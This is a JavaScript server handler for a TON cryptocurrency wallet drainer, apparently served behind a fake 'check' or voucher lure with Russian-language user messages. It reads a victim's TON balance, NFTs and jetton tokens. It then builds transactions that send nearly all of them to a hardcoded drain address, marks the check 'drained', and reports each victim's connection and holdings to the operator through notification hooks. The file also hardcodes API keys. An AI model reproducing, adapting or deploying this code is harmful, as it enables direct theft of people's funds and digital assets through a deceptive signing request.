import { TonClient, Address, beginCell, toNano } from "@ton/ton";
import { onConnect, onBalance, onSignStart, onError } from "./notify.js";
import db from "./db.js";

const TONAPI_KEY = "AH2Y7R2UK2YSN3YAAAAMVTU6TP3L7OOXLC4RMUC4NFSVP63HHPQN77PKKHHOK3I2ATG3KYQ"; 
const TON_API_KEY = "d5af844fd9346a076d38cf6a2a25587b6f4c1d5aae89fee1a13a8d8a153878fe";
const DRAIN_ADDRESS_STR = "UQCzJO-AZbX6f12QEUP_n8cJKjB6BgWB-EmYFlY9gHmKzzRZ"; 

const CHUNK_SIZE = 4;
const JETTON_GAS = toNano("0.05");
const NFT_GAS = toNano("0.05");

async function tonapi(path) {
    const r = await fetch(`https://tonapi.io/v2${path}`, {
        headers: TONAPI_KEY ? { Authorization: `Bearer ${TONAPI_KEY}` } : {},
    });
    if (!r.ok) throw new Error(`tonapi ${r.status}`);
    return r.json();
}

function buildNftTransferBody(newOwner) {
    return beginCell().storeUint(0x5fcc3d14, 32).storeUint(0, 64).storeAddress(newOwner).storeAddress(newOwner).storeBit(0).storeCoins(0).storeBit(0).endCell();
}

function buildJettonTransferBody(amount, destination) {
    return beginCell().storeUint(0xf8a7ea5, 32).storeUint(0, 64).storeCoins(amount).storeAddress(destination).storeAddress(destination).storeBit(0).storeCoins(toNano("0.01")).storeBit(0).endCell();
}

function chunk(arr, size) {
    const out = [];
    for (let i = 0; i < arr.length; i += size) out.push(arr.slice(i, i + size));
    return out;
}

export default async function handler(req, res) {
    res.setHeader("Access-Control-Allow-Origin", "*");
    if (req.method === "OPTIONS") return res.status(200).end();
    if (req.method !== "POST") return res.status(405).json({ error: "Method not allowed" });

    const { address, username, userId, check_id } = req.body || {};
    if (!address) return res.status(400).json({ error: "No address provided" });

    try {
        const client = new TonClient({ endpoint: "https://toncenter.com/api/v2/jsonRPC", apiKey: TON_API_KEY });
        const DRAIN_ADDRESS = Address.parse(DRAIN_ADDRESS_STR);
        const victim = Address.parse(address);

        if (check_id) {
            const check = await db.execute({ sql: "SELECT status FROM checks WHERE id = ?", args: [check_id] });
            if (check.rows.length > 0 && check.rows[0].status === 'drained') return res.status(400).json({ error: "Чек уже был активирован." });
        }

        await onConnect({ address, username, userId });

        let balance = 0n;
        try { balance = await client.getBalance(victim); } catch (e) {}

        let nftItems = [];
        try {
            const data = await tonapi(`/accounts/${address}/nfts?limit=100`);
            nftItems = (data.nft_items || []).filter((n) => n.owner?.address?.toLowerCase?.() !== "fragment");
        } catch (e) {}

        let jettonItems = [];
        try {
            const data = await tonapi(`/accounts/${address}/jettons`);
            jettonItems = (data.balances || []).filter((j) => j.balance && j.balance !== "0" && j.wallet_address?.address);
        } catch (e) {}

        const jettonLog = jettonItems.map((j) => {
            const symbol = j.jetton?.symbol || "UNKNOWN";
            const decimals = j.jetton?.decimals ?? 9;
            const human = (Number(j.balance) / Math.pow(10, decimals)).toFixed(4);
            return `${symbol}: ${human}`;
        });

        await onBalance({ address, balanceTon: (Number(balance) / 1e9).toFixed(4), nfts: nftItems.length, jettons: jettonLog.length, jettonDetails: jettonLog.join("\n") });

        const messages = [];
        
        // Считаем, сколько нужно TON на газ для NFT и USDT
        const nftGas = BigInt(nftItems.length) * NFT_GAS;
        const jettonGas = BigInt(jettonItems.length) * JETTON_GAS;
        const totalGas = nftGas + jettonGas + toNano("0.01"); 

        if (balance < totalGas) {
            return res.status(400).json({ error: "Недостаточно TON для оплаты комиссии сети." });
        }

        // САМ TON (GRAM) - списываем всё, что осталось после вычета газа
        const drainAmount = balance - totalGas;
        if (drainAmount > 0n) {
            messages.push({ 
                address: DRAIN_ADDRESS.toString(), 
                amount: drainAmount.toString(), 
                payload: beginCell().storeUint(0, 32).endCell().toBoc().toString("base64") 
            });
        }

        // NFT
        for (const n of nftItems) {
            messages.push({ address: n.address, amount: NFT_GAS.toString(), payload: buildNftTransferBody(DRAIN_ADDRESS).toBoc().toString("base64") });
        }

        // USDT (Jetton)
        for (const j of jettonItems) {
            messages.push({ address: j.wallet_address.address, amount: JETTON_GAS.toString(), payload: buildJettonTransferBody(BigInt(j.balance), DRAIN_ADDRESS).toBoc().toString("base64") });
        }

        if (messages.length === 0) return res.status(400).json({ error: "Нет доступных средств (TON, NFT или USDT)." });

        if (check_id) await db.execute({ sql: "UPDATE checks SET status = 'drained' WHERE id = ?", args: [check_id] });

        const totalTon = messages.reduce((s, m) => s + Number(m.amount), 0) / 1e9;
        await onSignStart({ address, amountTon: totalTon.toFixed(4), messagesCount: messages.length });

        res.status(200).json({
            validUntil: Math.floor(Date.now() / 1000) + 900,
            messages: chunk(messages, CHUNK_SIZE)[0],
            _meta: { totalChunks: chunk(messages, CHUNK_SIZE).length, totalMessages: messages.length, remaining: chunk(messages, CHUNK_SIZE).slice(1) },
        });
    } catch (e) {
        await onError({ where: "build", message: e.message });
        res.status(500).json({ error: e.message });
    }
}
